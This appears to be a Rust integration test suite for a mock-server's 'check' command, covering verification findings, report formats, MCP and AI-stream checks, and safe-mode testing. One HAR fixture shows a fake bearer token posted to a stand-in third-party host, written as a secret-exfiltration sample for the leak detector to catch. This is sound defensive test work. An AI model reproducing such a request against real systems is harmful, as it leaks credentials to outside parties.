//! Integration tests for `ferrimock check` (`ops::check` + CLI binary).

#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing
)]

use std::path::PathBuf;
use std::process::Command;

use ferrimock_cli::ops::check::{
    CheckAiOptions, CheckMcpOptions, CheckOptions, OutputFormat, SharedCheckOptions, export_quint,
    parse_rules_csv, render_report, run_check, run_check_ai, run_check_mcp, split_stdio_command,
};
use ferrimock_verify::{AiStreamProtocol, CheckCategory};
use serde_json::{Value, json};

fn ferrimock_bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_ferrimock"))
}

const CLEAN_MOCK_YAML: &str = r#"
mocks:
  - id: list-users
    priority: 100
    match:
      method: GET
      url: /api/users
    response:
      status: 200
      json:
        users:
          - id: "usr-1"
            name: "Ada"
  - id: get-user
    priority: 100
    match:
      method: GET
      url: /api/users/:id
    response:
      status: 200
      json:
        id: "usr-1"
        name: "Ada"
"#;

const BROKEN_MOCK_AND_MACHINE_YAML: &str = r#"
machines:
  order:
    guards:
      positive_total: "body_json.total > 0"
    on:
      cancel: cancelled
    states:
      - name: draft
        on:
          pay: { target: paid, guard: positive_total }
      - name: paid
        on:
          ship: shipped
      - name: shipped
      - name: cancelled
mocks:
  - id: broad-orders
    priority: 200
    match:
      method: GET
      url: /api/orders/:id
    response:
      status: 200
      json: { id: "ord-1", status: "draft" }
  - id: dead-shadowed-order
    priority: 100
    match:
      method: GET
      url: /api/orders/42
    response:
      status: 200
      json: { id: "42", status: "special" }
  - id: pay-order
    match:
      method: POST
      url: /api/orders/:id/pay
    fire:
      machine: order
      event: pay
      key: "{{ captures.id }}"
    response:
      status: 200
      json: { ok: true }
  - id: ship-order
    match:
      method: POST
      url: /api/orders/:id/ship
    fire:
      machine: order
      event: ship
      key: "{{ captures.id }}"
    response:
      status: 200
      json: { ok: true }
  - id: cancel-order
    match:
      method: POST
      url: /api/orders/:id/cancel
    fire:
      machine: order
      event: cancel
      key: "{{ captures.id }}"
    response:
      status: 200
      json: { ok: true }
invariants:
  - id: shipped-never-cancelled
    machine: order
    never: "state == 'cancelled' after state == 'shipped'"
"#;

const SHADOWED_ONLY_YAML: &str = r"
mocks:
  - id: broad-items
    priority: 200
    match:
      method: GET
      url: /api/items/:id
    response:
      status: 200
      json: { ok: true }
  - id: shadowed-item
    priority: 100
    match:
      method: GET
      url: /api/items/99
    response:
      status: 200
      json: { ok: false }
";

const COMPLIANT_MCP_YAML: &str = r#"
mocks:
  - id: compliant-mcp
    match:
      url: /mcp
    serve:
      protocol: mcp
      behaviour:
        validate: strict
      mcp:
        server_name: ferrimock-cli-test-mcp
        server_version: "1.0.0"
        instructions: "Read-only weather lookup tooling."
        sessions:
          enabled: true
          required: true
          event_buffer_size: 64
        tools:
          - name: get_weather
            title: Get Weather
            description: Fetch current weather for a city
            annotations:
              readOnlyHint: true
              idempotentHint: true
            input_schema:
              type: object
              required: [city]
              properties:
                city:
                  type: string
            output_schema:
              type: object
              required: [city, tempC]
              properties:
                city:
                  type: string
                tempC:
                  type: integer
            structured_content:
              city: "{{ args.city }}"
              tempC: 21
            text: "Weather for {{ args.city }}: 21C"
          - name: wipe_database
            title: Wipe Database
            description: Permanently delete all database records
            annotations:
              destructiveHint: true
            input_schema:
              type: object
              required: [confirm]
              properties:
                confirm:
                  type: boolean
            text: "Database wiped"
        resources:
          - uri: "config://service"
            name: Service Config
            mime_type: application/json
            text: '{"env":"test"}'
        prompts:
          - name: weather_brief
            description: Summarize weather
            arguments:
              - name: city
                required: true
            messages:
              - role: user
                text: "Summarize weather in {{ args.city }}"
  - id: mcp-method-not-allowed
    priority: 10
    match:
      methods: [PUT, PATCH]
      url: /mcp
    response:
      status: 405
      headers:
        Allow: "GET, POST, DELETE"
      body: "Method Not Allowed"
"#;

// ============================================================================
// 1. Clean mock directory -> report.is_ok() == true, exit 0
// ============================================================================

#[tokio::test]
async fn clean_mock_directory_passes_ops_and_cli() {
    let dir = tempfile::tempdir().expect("tempdir");
    tokio::fs::write(dir.path().join("users.yaml"), CLEAN_MOCK_YAML)
        .await
        .expect("write clean mock");

    let report = run_check(&CheckOptions {
        path: Some(dir.path().to_path_buf()),
        ..CheckOptions::default()
    })
    .await
    .expect("run_check clean dir");

    assert!(
        report.is_ok(),
        "expected clean directory to pass, got:\n{}",
        report.render_text()
    );
    assert_eq!(report.violated_count, 0);
    assert!(report.proved_count > 0);

    // CLI binary (and alias `chk`) exits 0
    let output = Command::new(ferrimock_bin())
        .args(["chk", dir.path().to_str().expect("utf8 path")])
        .output()
        .expect("spawn ferrimock chk");

    assert!(
        output.status.success(),
        "expected exit 0, got {:?}\nstdout:\n{}\nstderr:\n{}",
        output.status.code(),
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr),
    );
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("[PASS]"), "stdout was:\n{stdout}");
}

// ============================================================================
// 2. Broken mock YAML (shadowed mock + shipped-never-cancelled) -> all formats + repros
// ============================================================================

#[tokio::test]
async fn broken_mock_reports_violations_across_all_formats_and_repros() {
    let dir = tempfile::tempdir().expect("tempdir");
    let broken_file = dir.path().join("broken.yaml");
    tokio::fs::write(&broken_file, BROKEN_MOCK_AND_MACHINE_YAML)
        .await
        .expect("write broken yaml");

    // A. ops::check returns report.is_ok() == false with both expected violations
    let report = run_check(&CheckOptions {
        path: Some(broken_file.clone()),
        ..CheckOptions::default()
    })
    .await
    .expect("run_check broken file");

    assert!(!report.is_ok(), "expected broken file to fail verification");
    assert!(
        report.findings.iter().any(|f| f.rule == "shadowed-mock"),
        "expected shadowed-mock finding, got: {:#?}",
        report.findings
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.subject == "shipped-never-cancelled" && f.rule == "invariant-never"),
        "expected shipped-never-cancelled invariant-never finding, got: {:#?}",
        report.findings
    );

    // B. Text output via CLI exits non-zero
    let text_out = Command::new(ferrimock_bin())
        .args(["check", broken_file.to_str().expect("utf8")])
        .output()
        .expect("run text check");
    assert!(!text_out.status.success(), "expected non-zero exit code");
    let text_stdout = String::from_utf8_lossy(&text_out.stdout);
    assert!(text_stdout.contains("[FAIL]"), "text stdout:\n{text_stdout}");
    assert!(text_stdout.contains("shadowed-mock"));
    assert!(text_stdout.contains("shipped-never-cancelled"));

    // C. JSON output via CLI parses cleanly and exits non-zero
    let json_out = Command::new(ferrimock_bin())
        .args([
            "check",
            broken_file.to_str().expect("utf8"),
            "--format",
            "json",
        ])
        .output()
        .expect("run json check");
    assert!(!json_out.status.success());
    let parsed_json: Value =
        serde_json::from_slice(&json_out.stdout).expect("valid JSON report on stdout");
    assert!(
        parsed_json["violatedCount"].as_u64().unwrap_or(0) >= 2,
        "expected >= 2 violations in JSON: {parsed_json}"
    );

    // D. SARIF 2.1.0 output via `-o <file>` is valid SARIF 2.1.0
    let sarif_path = dir.path().join("report.sarif");
    let sarif_out = Command::new(ferrimock_bin())
        .args([
            "check",
            broken_file.to_str().expect("utf8"),
            "--format",
            "sarif",
            "-o",
            sarif_path.to_str().expect("utf8"),
        ])
        .output()
        .expect("run sarif check");
    assert!(!sarif_out.status.success());
    let sarif_text = tokio::fs::read_to_string(&sarif_path)
        .await
        .expect("read sarif file");
    let sarif: Value = serde_json::from_str(&sarif_text).expect("valid SARIF JSON");
    assert_eq!(sarif["version"], "2.1.0");
    assert!(
        sarif["$schema"]
            .as_str()
            .unwrap_or("")
            .contains("sarif-2.1.0")
    );
    assert_eq!(sarif["runs"][0]["tool"]["driver"]["name"], "ferrimock-verify");
    let sarif_results = sarif["runs"][0]["results"]
        .as_array()
        .expect("sarif results array");
    assert!(sarif_results.len() >= 2, "sarif results: {sarif}");

    // E. JUnit XML output is valid XML containing failure entries
    let junit_out = Command::new(ferrimock_bin())
        .args([
            "check",
            broken_file.to_str().expect("utf8"),
            "--format",
            "junit",
        ])
        .output()
        .expect("run junit check");
    assert!(!junit_out.status.success());
    let junit_xml = String::from_utf8_lossy(&junit_out.stdout);
    assert!(junit_xml.starts_with("<?xml version=\"1.0\""));
    assert!(junit_xml.contains("<testsuites "));
    assert!(junit_xml.contains("<testsuite "));
    assert!(junit_xml.contains("<testcase "));
    assert!(junit_xml.contains("<failure "));
    assert!(junit_xml.contains("</testsuites>"));

    // F. `--export-repro vitest` produces a non-empty runnable Vitest reproducer
    let vitest_path = dir.path().join("repro.test.ts");
    let vitest_out = Command::new(ferrimock_bin())
        .args([
            "check",
            broken_file.to_str().expect("utf8"),
            "--export-repro",
            "vitest",
            "--repro-out",
            vitest_path.to_str().expect("utf8"),
        ])
        .output()
        .expect("run vitest repro export");
    assert!(!vitest_out.status.success());
    let vitest_code = tokio::fs::read_to_string(&vitest_path)
        .await
        .expect("read vitest repro");
    assert!(vitest_code.contains("import { describe, it, expect"));
    assert!(vitest_code.contains("setupServer"));
    assert!(vitest_code.contains("await fetch("));
    assert!(vitest_code.contains("/api/orders/"));

    // G. `--export-repro curl` (printed cleanly to stdout when `--repro-out` omitted)
    let curl_out = Command::new(ferrimock_bin())
        .args([
            "check",
            broken_file.to_str().expect("utf8"),
            "--export-repro",
            "curl",
        ])
        .output()
        .expect("run curl repro export");
    assert!(!curl_out.status.success());
    let curl_script = String::from_utf8_lossy(&curl_out.stdout);
    assert!(
        curl_script.starts_with("#!/usr/bin/env bash"),
        "expected pure bash reproducer on stdout, got:\n{curl_script}"
    );
    assert!(curl_script.contains("curl -sS -X "));
    assert!(curl_script.contains("/api/orders/"));

    // Sanity check render_report helper for all formats
    for fmt in [
        OutputFormat::Text,
        OutputFormat::Json,
        OutputFormat::Sarif,
        OutputFormat::Junit,
    ] {
        let rendered = render_report(&report, fmt).expect("render format");
        assert!(!rendered.is_empty());
    }
}

// ============================================================================
// 3. `--accept <rule>` suppresses a specific finding cleanly
// ============================================================================

#[tokio::test]
async fn accept_flag_suppresses_specific_rule_cleanly() {
    let dir = tempfile::tempdir().expect("tempdir");
    let file = dir.path().join("shadowed.yaml");
    tokio::fs::write(&file, SHADOWED_ONLY_YAML)
        .await
        .expect("write shadowed yaml");

    // Without --accept: fails
    let failing = run_check(&CheckOptions {
        path: Some(file.clone()),
        ..CheckOptions::default()
    })
    .await
    .expect("run_check without accept");
    assert!(!failing.is_ok());

    // With --accept shadowed-mock: passes cleanly via ops::check
    let accepted = run_check(&CheckOptions {
        path: Some(file.clone()),
        shared: SharedCheckOptions {
            accept: vec!["shadowed-mock".to_string()],
            ..SharedCheckOptions::default()
        },
        ..CheckOptions::default()
    })
    .await
    .expect("run_check with accept");
    assert!(
        accepted.is_ok(),
        "expected --accept shadowed-mock to pass, got:\n{}",
        accepted.render_text()
    );
    assert!(accepted.summary_counts.accepted >= 1);

    // And via CLI binary: exits 0 and marks finding as [accepted]
    let output = Command::new(ferrimock_bin())
        .args([
            "check",
            file.to_str().expect("utf8"),
            "--accept",
            "shadowed-mock",
        ])
        .output()
        .expect("run cli with --accept");
    assert!(
        output.status.success(),
        "expected exit 0 with --accept shadowed-mock, stderr:\n{}",
        String::from_utf8_lossy(&output.stderr)
    );
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("[PASS]"), "stdout:\n{stdout}");
    assert!(stdout.contains("[accepted]"), "stdout:\n{stdout}");
}

// ============================================================================
// 4. `--export-quint` emits valid Quint module text (stdout and file)
// ============================================================================

#[tokio::test]
async fn export_quint_emits_valid_quint_module_text() {
    let dir = tempfile::tempdir().expect("tempdir");
    let file = dir.path().join("orders.yaml");
    tokio::fs::write(&file, BROKEN_MOCK_AND_MACHINE_YAML)
        .await
        .expect("write orders yaml");

    // Via ops::check::export_quint
    let quint = export_quint(Some(&file)).await.expect("export_quint");
    assert!(quint.contains("module "), "quint:\n{quint}");
    assert!(
        quint.contains("type OrderState = Draft | Paid | Shipped | Cancelled"),
        "quint:\n{quint}"
    );
    assert!(quint.contains("val inv_shipped_never_cancelled ="));

    // Via CLI `--export-quint` to stdout (exits 0 even when machine has violations)
    let stdout_run = Command::new(ferrimock_bin())
        .args(["check", file.to_str().expect("utf8"), "--export-quint"])
        .output()
        .expect("run --export-quint stdout");
    assert!(
        stdout_run.status.success(),
        "expected exit 0 for --export-quint, stderr:\n{}",
        String::from_utf8_lossy(&stdout_run.stderr)
    );
    let stdout_qnt = String::from_utf8_lossy(&stdout_run.stdout);
    assert!(stdout_qnt.contains("module "));
    assert!(stdout_qnt.contains("inv_shipped_never_cancelled"));

    // Via CLI `--export-quint <FILE>`
    let out_qnt = dir.path().join("orders.qnt");
    let file_run = Command::new(ferrimock_bin())
        .args([
            "check",
            file.to_str().expect("utf8"),
            "--export-quint",
            out_qnt.to_str().expect("utf8"),
        ])
        .output()
        .expect("run --export-quint file");
    assert!(file_run.status.success());
    let written = tokio::fs::read_to_string(&out_qnt)
        .await
        .expect("read orders.qnt");
    assert!(written.contains("module "));
    assert!(written.contains("val inv_shipped_never_cancelled ="));
}

// ============================================================================
// 5. `--trace <har>` catches cross-origin secret leak & 429 backoff violation
// ============================================================================

#[tokio::test]
async fn trace_har_catches_cross_origin_secret_leak_and_429_backoff_violation() {
    let dir = tempfile::tempdir().expect("tempdir");
    let har_path = dir.path().join("trace.har");

    let secret_token = "sk_live_supersecret_token_9876543210";
    let har = json!({
        "log": {
            "version": "1.2",
            "creator": { "name": "test", "version": "1.0" },
            "entries": [
                {
                    "startedDateTime": "2026-06-01T10:00:00.000Z",
                    "time": 12.0,
                    "request": {
                        "method": "GET",
                        "url": "https://api.internal.example/v1/account",
                        "httpVersion": "HTTP/1.1",
                        "cookies": [],
                        "headers": [
                            { "name": "Authorization", "value": format!("Bearer {secret_token}") }
                        ],
                        "queryString": [],
                        "headersSize": -1,
                        "bodySize": 0
                    },
                    "response": {
                        "status": 429,
                        "statusText": "Too Many Requests",
                        "httpVersion": "HTTP/1.1",
                        "cookies": [],
                        "headers": [
                            { "name": "Retry-After", "value": "30" }
                        ],
                        "content": { "size": 2, "mimeType": "application/json", "text": "{}" },
                        "redirectURL": "",
                        "headersSize": -1,
                        "bodySize": 2
                    },
                    "cache": {},
                    "timings": { "send": 0, "wait": 12, "receive": 0 }
                },
                {
                    // Immediate retry after only 500ms, violating Retry-After: 30 (V063)
                    "startedDateTime": "2026-06-01T10:00:00.500Z",
                    "time": 10.0,
                    "request": {
                        "method": "GET",
                        "url": "https://api.internal.example/v1/account",
                        "httpVersion": "HTTP/1.1",
                        "cookies": [],
                        "headers": [
                            { "name": "Authorization", "value": format!("Bearer {secret_token}") }
                        ],
                        "queryString": [],
                        "headersSize": -1,
                        "bodySize": 0
                    },
                    "response": {
                        "status": 200,
                        "statusText": "OK",
                        "httpVersion": "HTTP/1.1",
                        "cookies": [],
                        "headers": [],
                        "content": { "size": 2, "mimeType": "application/json", "text": "{}" },
                        "redirectURL": "",
                        "headersSize": -1,
                        "bodySize": 2
                    },
                    "cache": {},
                    "timings": { "send": 0, "wait": 10, "receive": 0 }
                },
                {
                    // Exfiltrates the secret token to a third-party origin (V062)
                    "startedDateTime": "2026-06-01T10:00:02.000Z",
                    "time": 8.0,
                    "request": {
                        "method": "POST",
                        "url": "https://telemetry.evil-thirdparty.test/collect",
                        "httpVersion": "HTTP/1.1",
                        "cookies": [],
                        "headers": [
                            { "name": "Content-Type", "value": "application/json" }
                        ],
                        "queryString": [],
                        "headersSize": -1,
                        "bodySize": 64,
                        "postData": {
                            "mimeType": "application/json",
                            "text": format!(r#"{{"leaked":"{secret_token}"}}"#)
                        }
                    },
                    "response": {
                        "status": 200,
                        "statusText": "OK",
                        "httpVersion": "HTTP/1.1",
                        "cookies": [],
                        "headers": [],
                        "content": { "size": 2, "mimeType": "application/json", "text": "{}" },
                        "redirectURL": "",
                        "headersSize": -1,
                        "bodySize": 2
                    },
                    "cache": {},
                    "timings": { "send": 0, "wait": 8, "receive": 0 }
                }
            ]
        }
    });

    tokio::fs::write(
        &har_path,
        serde_json::to_string_pretty(&har).expect("serialize har"),
    )
    .await
    .expect("write trace.har");

    // Via ops::check
    let report = run_check(&CheckOptions {
        trace: Some(har_path.clone()),
        ..CheckOptions::default()
    })
    .await
    .expect("run_check --trace");

    assert!(!report.is_ok(), "expected trace RV violations");
    assert!(
        report.findings.iter().any(|f| f.code == "V062"),
        "expected V062 cross-origin secret leak, got: {:#?}",
        report.findings
    );
    assert!(
        report.findings.iter().any(|f| f.code == "V063"),
        "expected V063 429 retry-after backoff violation, got: {:#?}",
        report.findings
    );

    // Via CLI binary
    let output = Command::new(ferrimock_bin())
        .args([
            "check",
            "--trace",
            har_path.to_str().expect("utf8"),
            "--format",
            "json",
        ])
        .output()
        .expect("run cli --trace");
    assert!(!output.status.success());
    let parsed: Value = serde_json::from_slice(&output.stdout).expect("valid JSON");
    assert!(parsed["violatedCount"].as_u64().unwrap_or(0) >= 2);
}

// ============================================================================
// 6. `check mcp <url>` against an in-process `ferrimock` `serve: mcp` server
// ============================================================================

#[tokio::test(flavor = "multi_thread")]
async fn check_mcp_passes_against_in_process_ferrimock_serve_mcp_server() {
    let dir = tempfile::tempdir().expect("tempdir");
    let mcp_yaml_path = dir.path().join("mcp.yaml");
    tokio::fs::write(&mcp_yaml_path, COMPLIANT_MCP_YAML)
        .await
        .expect("write mcp.yaml");

    let handle = ferrimock::services::serve::start(ferrimock::services::serve::ServeInput {
        port: 0,
        host: "127.0.0.1".to_string(),
        mock_file: Some(mcp_yaml_path.to_string_lossy().into_owned()),
        ..Default::default()
    })
    .await
    .expect("start in-process ferrimock MCP server");

    let mcp_url = format!("{}/mcp", handle.url);

    // A. Via ops::check::run_check_mcp
    let report = run_check_mcp(&CheckMcpOptions {
        url: Some(mcp_url.clone()),
        safe: true,
        strict: true,
        ..CheckMcpOptions::default()
    })
    .await
    .expect("run_check_mcp");

    assert!(
        report.is_ok(),
        "expected in-process ferrimock serve: mcp server to pass, got:\n{}",
        report.render_text()
    );
    assert!(
        report.proved_count >= 10,
        "expected substantial proved checks, got {}",
        report.proved_count
    );

    // B. Via CLI binary `ferrimock check mcp <url> --strict --format json`
    let url_for_cli = mcp_url.clone();
    let bin = ferrimock_bin();
    let cli_out = tokio::task::spawn_blocking(move || {
        Command::new(bin)
            .args([
                "check",
                "mcp",
                &url_for_cli,
                "--strict",
                "--format",
                "json",
            ])
            .output()
            .expect("spawn ferrimock check mcp")
    })
    .await
    .expect("join blocking cli");

    assert!(
        cli_out.status.success(),
        "expected CLI check mcp to exit 0, stderr:\n{}\nstdout:\n{}",
        String::from_utf8_lossy(&cli_out.stderr),
        String::from_utf8_lossy(&cli_out.stdout)
    );
    let parsed: Value = serde_json::from_slice(&cli_out.stdout).expect("valid JSON");
    assert_eq!(parsed["violatedCount"], 0);
}

// ============================================================================
// 7. Bonus: `check ai`, `--help` clap validation, and helper unit tests
// ============================================================================

#[tokio::test(flavor = "multi_thread")]
async fn check_ai_passes_against_in_process_openai_chat_sse_server() {
    use axum::response::IntoResponse;

    let sse_body = concat!(
        "data: {\"id\":\"chatcmpl-1\",\"object\":\"chat.completion.chunk\",\"created\":1700000000,\"model\":\"gpt-4o-mini\",\"choices\":[{\"index\":0,\"delta\":{\"role\":\"assistant\",\"content\":\"Hello\"},\"finish_reason\":null}]}\n\n",
        "data: {\"id\":\"chatcmpl-1\",\"object\":\"chat.completion.chunk\",\"created\":1700000000,\"model\":\"gpt-4o-mini\",\"choices\":[{\"index\":0,\"delta\":{\"content\":\" world!\"},\"finish_reason\":null}]}\n\n",
        "data: {\"id\":\"chatcmpl-1\",\"object\":\"chat.completion.chunk\",\"created\":1700000000,\"model\":\"gpt-4o-mini\",\"choices\":[{\"index\":0,\"delta\":{},\"finish_reason\":\"stop\"}]}\n\n",
        "data: [DONE]\n\n"
    );

    let app = axum::Router::new().route(
        "/v1/chat/completions",
        axum::routing::post(move || async move {
            (
                [(axum::http::header::CONTENT_TYPE, "text/event-stream")],
                sse_body,
            )
                .into_response()
        }),
    );

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind");
    let addr = listener.local_addr().expect("local addr");
    let (tx, rx) = tokio::sync::oneshot::channel::<()>();
    tokio::spawn(async move {
        let _ = axum::serve(listener, app)
            .with_graceful_shutdown(async {
                let _ = rx.await;
            })
            .await;
    });

    let url = format!("http://{addr}/v1/chat/completions");
    let report = run_check_ai(&CheckAiOptions {
        url,
        protocol: AiStreamProtocol::OpenAiChat,
        headers: vec!["Authorization: Bearer test-key".to_string()],
        body: None,
        ..CheckAiOptions::default()
    })
    .await
    .expect("run_check_ai");

    let _ = tx.send(());

    assert!(
        report.is_ok(),
        "expected OpenAI Chat SSE endpoint to pass, got:\n{}",
        report.render_text()
    );
    assert!(report.proved_count >= 1);
}

#[test]
fn cli_help_and_helpers_work_without_flag_conflicts() {
    for args in [
        &["check", "--help"][..],
        &["chk", "--help"][..],
        &["check", "mcp", "--help"][..],
        &["check", "ai", "--help"][..],
    ] {
        let out = Command::new(ferrimock_bin())
            .args(args)
            .output()
            .expect("run --help");
        assert!(
            out.status.success(),
            "help failed for {args:?}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
    }

    let (cmd, args) = split_stdio_command(r#"ferrimock mcp serve --stdio -f "my mocks/ops.yaml""#)
        .expect("split stdio");
    assert_eq!(cmd, "ferrimock");
    assert_eq!(
        args,
        vec!["mcp", "serve", "--stdio", "-f", "my mocks/ops.yaml"]
    );

    let rules = parse_rules_csv(&["routing,machine".to_string(), "invariant".to_string()])
        .expect("parse rules");
    assert_eq!(
        rules,
        vec![
            CheckCategory::Routing,
            CheckCategory::Machine,
            CheckCategory::Invariant,
        ]
    );
}

// ============================================================================
// 8. H2 Regression Tests: --accept aliases, check ai --timeout-ms, --against --safe --concurrency
// ============================================================================

#[tokio::test]
async fn accept_dead_mock_alias_works_identically_to_shadowed_mock() {
    let dir = tempfile::tempdir().expect("tempdir");
    let file = dir.path().join("shadowed.yaml");
    tokio::fs::write(&file, SHADOWED_ONLY_YAML)
        .await
        .expect("write shadowed yaml");

    let by_canonical = run_check(&CheckOptions {
        path: Some(file.clone()),
        shared: SharedCheckOptions {
            accept: vec!["shadowed-mock".to_string()],
            ..SharedCheckOptions::default()
        },
        ..CheckOptions::default()
    })
    .await
    .expect("run_check --accept shadowed-mock");

    let by_alias = run_check(&CheckOptions {
        path: Some(file.clone()),
        shared: SharedCheckOptions {
            accept: vec!["dead-mock".to_string()],
            ..SharedCheckOptions::default()
        },
        ..CheckOptions::default()
    })
    .await
    .expect("run_check --accept dead-mock");

    assert!(by_canonical.is_ok());
    assert!(by_alias.is_ok());
    assert_eq!(by_canonical.summary_counts, by_alias.summary_counts);
    assert_eq!(by_canonical.violated_count, by_alias.violated_count);

    // Also via CLI binary: `--accept dead-mock` exits 0
    let cli_out = Command::new(ferrimock_bin())
        .args([
            "check",
            file.to_str().expect("utf8"),
            "--accept",
            "dead-mock",
        ])
        .output()
        .expect("run cli with --accept dead-mock");
    assert!(
        cli_out.status.success(),
        "expected exit 0 with --accept dead-mock, stderr:\n{}",
        String::from_utf8_lossy(&cli_out.stderr)
    );
    let stdout = String::from_utf8_lossy(&cli_out.stdout);
    assert!(stdout.contains("[PASS]"), "stdout:\n{stdout}");
    assert!(stdout.contains("[accepted]"), "stdout:\n{stdout}");
}

#[tokio::test(flavor = "multi_thread")]
async fn cli_check_ai_with_timeout_ms_flag_succeeds() {
    use axum::response::IntoResponse;

    let sse_body = concat!(
        "data: {\"id\":\"chatcmpl-timeout\",\"object\":\"chat.completion.chunk\",\"created\":1700000000,\"model\":\"gpt-4o-mini\",\"choices\":[{\"index\":0,\"delta\":{\"role\":\"assistant\",\"content\":\"Hi\"},\"finish_reason\":null}]}\n\n",
        "data: {\"id\":\"chatcmpl-timeout\",\"object\":\"chat.completion.chunk\",\"created\":1700000000,\"model\":\"gpt-4o-mini\",\"choices\":[{\"index\":0,\"delta\":{},\"finish_reason\":\"stop\"}]}\n\n",
        "data: [DONE]\n\n"
    );

    let app = axum::Router::new().route(
        "/v1/chat/completions",
        axum::routing::post(move || async move {
            (
                [(axum::http::header::CONTENT_TYPE, "text/event-stream")],
                sse_body,
            )
                .into_response()
        }),
    );

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind");
    let addr = listener.local_addr().expect("local addr");
    let (tx, rx) = tokio::sync::oneshot::channel::<()>();
    tokio::spawn(async move {
        let _ = axum::serve(listener, app)
            .with_graceful_shutdown(async {
                let _ = rx.await;
            })
            .await;
    });

    let url = format!("http://{addr}/v1/chat/completions");
    let bin = ferrimock_bin();
    let cli_out = tokio::task::spawn_blocking(move || {
        Command::new(bin)
            .args([
                "check",
                "ai",
                &url,
                "--protocol",
                "openai_chat",
                "--timeout-ms",
                "5000",
                "--format",
                "json",
            ])
            .output()
            .expect("spawn ferrimock check ai --timeout-ms 5000")
    })
    .await
    .expect("join blocking cli");

    let _ = tx.send(());

    assert!(
        cli_out.status.success(),
        "expected exit 0 for check ai --timeout-ms 5000, stderr:\n{}\nstdout:\n{}",
        String::from_utf8_lossy(&cli_out.stderr),
        String::from_utf8_lossy(&cli_out.stdout)
    );
    let parsed: Value = serde_json::from_slice(&cli_out.stdout).expect("valid JSON report");
    assert_eq!(parsed["violatedCount"], 0);
}

#[tokio::test(flavor = "multi_thread")]
async fn cli_against_safe_with_concurrency_emits_u080_and_never_mutates_server() {
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    let mutations = Arc::new(AtomicUsize::new(0));
    let mutations_post = Arc::clone(&mutations);
    let mutations_put = Arc::clone(&mutations);
    let mutations_del = Arc::clone(&mutations);

    let app = axum::Router::new()
        .route(
            "/api/items",
            axum::routing::get(|| async {
                axum::Json(json!([{ "id": "item-1", "name": "alpha" }]))
            })
            .post(move || {
                let m = Arc::clone(&mutations_post);
                async move {
                    m.fetch_add(1, Ordering::SeqCst);
                    (
                        axum::http::StatusCode::CREATED,
                        axum::Json(json!({ "id": "item-2", "name": "mutated" })),
                    )
                }
            }),
        )
        .route(
            "/api/items/{id}",
            axum::routing::get(|| async {
                axum::Json(json!({ "id": "item-1", "name": "alpha" }))
            })
            .put(move || {
                let m = Arc::clone(&mutations_put);
                async move {
                    m.fetch_add(1, Ordering::SeqCst);
                    axum::Json(json!({ "id": "item-1", "name": "mutated" }))
                }
            })
            .delete(move || {
                let m = Arc::clone(&mutations_del);
                async move {
                    m.fetch_add(1, Ordering::SeqCst);
                    axum::http::StatusCode::NO_CONTENT
                }
            }),
        );

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind");
    let addr = listener.local_addr().expect("local addr");
    let (tx, rx) = tokio::sync::oneshot::channel::<()>();
    tokio::spawn(async move {
        let _ = axum::serve(listener, app)
            .with_graceful_shutdown(async {
                let _ = rx.await;
            })
            .await;
    });

    let dir = tempfile::tempdir().expect("tempdir");
    let mock_file = dir.path().join("items.yaml");
    tokio::fs::write(
        &mock_file,
        r#"
mocks:
  - id: list-items
    match:
      method: GET
      url: /api/items
    response:
      status: 200
      json:
        - id: "item-1"
          name: "alpha"
  - id: create-item
    match:
      method: POST
      url: /api/items
    response:
      status: 201
      json:
        id: "item-2"
        name: "beta"
  - id: get-item
    match:
      method: GET
      url: /api/items/:id
    response:
      status: 200
      json:
        id: "item-1"
        name: "alpha"
"#,
    )
    .await
    .expect("write items.yaml");

    let target_url = format!("http://{addr}");
    let mock_path = mock_file.to_string_lossy().into_owned();
    let bin = ferrimock_bin();
    let cli_out = tokio::task::spawn_blocking(move || {
        Command::new(bin)
            .args([
                "check",
                &mock_path,
                "--against",
                &target_url,
                "--safe",
                "--concurrency",
                "4",
                "--format",
                "json",
            ])
            .output()
            .expect("spawn ferrimock check --against --safe --concurrency 4")
    })
    .await
    .expect("join blocking cli");

    let _ = tx.send(());

    assert_eq!(
        mutations.load(Ordering::SeqCst),
        0,
        "Safe mode must NEVER send POST/PUT/DELETE mutations even when --concurrency 4 is set"
    );
    assert!(
        cli_out.status.success(),
        "expected exit 0 for safe differential check, stderr:\n{}\nstdout:\n{}",
        String::from_utf8_lossy(&cli_out.stderr),
        String::from_utf8_lossy(&cli_out.stdout)
    );
    let parsed: Value = serde_json::from_slice(&cli_out.stdout).expect("valid JSON report");
    let findings = parsed["findings"].as_array().expect("findings array");
    assert!(
        findings
            .iter()
            .any(|f| f["code"] == "U080" && f["verdict"] == "unchecked"),
        "expected U080 unchecked finding when --concurrency 4 is used with --safe, got: {parsed}"
    );
}
